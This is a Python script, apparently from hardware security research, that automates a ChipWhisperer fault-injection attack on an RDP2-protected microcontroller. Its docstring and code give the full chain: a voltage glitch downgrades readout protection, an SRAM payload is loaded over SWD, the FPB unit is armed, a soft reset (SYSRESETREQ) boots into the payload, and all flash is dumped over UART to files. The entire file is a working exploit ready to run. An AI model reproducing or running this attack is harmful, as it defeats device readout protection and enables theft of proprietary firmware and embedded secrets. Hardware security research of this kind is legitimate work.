#!/usr/bin/env python
"""fpb_jg_dump_softreset.py - THE FIX, per Grand's "NEW RDP2 ATTACK METHODOLOGY"
(REcon 2026 slides) + Lennert's Discord note.

Root cause found 2026-11-28 by reading Grand's slides: the final flash-boot reset
must be a SOFT RESET (SYSRESETREQ), NOT a pin NRST. A pin NRST / power cycle
RE-EVALUATES the option bytes -> reverts to RDP2 -> breaks the transient downgrade
-> flash masked -> reset vector reads 0xFF -> 0xFFFFFFFE lockup (exactly what we saw).
A soft reset resets the core but does NOT reload option bytes, so the transient RDP1
(flash accessibility) and the armed FPB BOTH persist, and stage2 runs in flash-boot
context "still thinking it's executing from flash" (Grand slide step 6).

Methodology (his slides):
  1. downgrade RDP2->RDP1 (glitch)                                   [land_rdp1]
  2. load payload to SRAM                                            [SWD]
  3. execute stage1 from SRAM (BOOT0=1,BOOT1=1), SRAM persists       [SYSRESETREQ]
  4. stage1 arms FPB (redirect reset vector -> stage2 in SRAM)
  5. SOFT RESET with BOOT0=0 -> flash-boot                           [SYSRESETREQ] <-- was pin NRST
  6. FPB remaps reset vector -> stage2 runs (RDP1 persists, flash readable)
  7. stage2 dumps all flash over UART

Env: EXT_MIN(132900) EXT_MAX(133600) REPEAT(11) MAXSHOTS(4000)
Run: /home/tdaly/.cwvenv/bin/python fpb_jg_dump_softreset.py
"""
import os, time, struct
import chipwhisperer as cw
import fpb_jg_dump as F
from fpb_jg_dump import (PAYLOAD, SRAM, FP_CTRL, NRST, REGIONS,
                         land_rdp1, swd_open, rdp_of, sysreset, ser_open, read_data)

HERE = os.path.dirname(os.path.abspath(__file__))

def configure(scope):
    scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try: scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=F.REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

def main():
    payload=open(PAYLOAD,'rb').read()
    print(f'[+] payload {len(payload)}B',flush=True)
    scope=cw.scope(); configure(scope)

    # (1) downgrade -> RDP1
    print('[.] (1) downgrade glitch -> RDP1 ...',flush=True)
    land_rdp1(scope)
    # (2) payload -> SRAM
    for i in range(0,len(payload),4):
        F._dev.set_mem32(SRAM+i, struct.unpack('<I', payload[i:i+4].ljust(4,b'\0'))[0])
    rb=b''.join(struct.pack('<I', F._dev.get_mem32(SRAM+i)) for i in range(0,len(payload),4))[:len(payload)]
    print(f'[+] (2) payload loaded  verify={"OK" if rb==payload else "MISMATCH"}',flush=True)
    if rb!=payload: print('[!] payload verify failed'); return
    # (3) SOFT RESET with BOOT0=1 -> SRAM-boot runs stage1 (SRAM persists; no power cut)
    scope.io.tio1=True; time.sleep(0.01)
    sysreset(); swd_open(); time.sleep(0.1)
    fpc=F._dev.get_mem32(FP_CTRL); rdp=rdp_of()
    print(f'[+] (3/4) stage1 ran: FP_CTRL=0x{fpc:08x}(EN={fpc&1}) RDP=0x{rdp:02x}',flush=True)
    if not (fpc&1 and rdp==0xff):
        print('[!] FPB not armed / RDP lost - abort'); return
    # (5) SOFT RESET with BOOT0=0 -> flash-boot (option bytes NOT reloaded -> RDP1 persists)
    #     THE FIX: SYSRESETREQ, not pin NRST. Keep SWD only to issue it; don't touch after.
    print('[.] (5) SOFT RESET (SYSRESETREQ), BOOT0=0 -> flash-boot -> FPB -> stage2 ...',flush=True)
    scope.io.tio1=False; time.sleep(0.02)
    sysreset()                                   # <-- soft reset instead of pin NRST
    time.sleep(0.3)
    # (6/7) stage2 should greet + dump flash
    ser=ser_open(); greet=b''; t0=time.time()
    while time.time()-t0 < 8:
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.08)
        greet=ser.read(64)
        if b'stage 2' in greet: break
    print(f'[+] stage2 greeting: {greet!r}',flush=True)
    if b'stage 2' not in greet:
        print('[!] stage2 did NOT greet. last bytes:', repr(greet),flush=True)
        scope.io.tio1=True; return
    os.makedirs(os.path.join(HERE,'dumps'),exist_ok=True)
    for name,addr,length in REGIONS:
        try:
            data=read_data(ser,addr,length)
            if name=='uid': data=b''.join(reversed([data[i:i+4] for i in range(0,12,4)]))
            fp=os.path.join(HERE,'dumps',f'soft_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
            nonff=sum(1 for b in data if b!=0xFF)
            print(f'[+] {name} @0x{addr:08x} {length}B non-FF={nonff} -> {fp}',flush=True)
        except Exception as e:
            print(f'[!] {name} @0x{addr:08x} failed: {e!r}',flush=True)
    scope.io.tio1=True
    print('[.] done.',flush=True)

if __name__=='__main__':
    main()
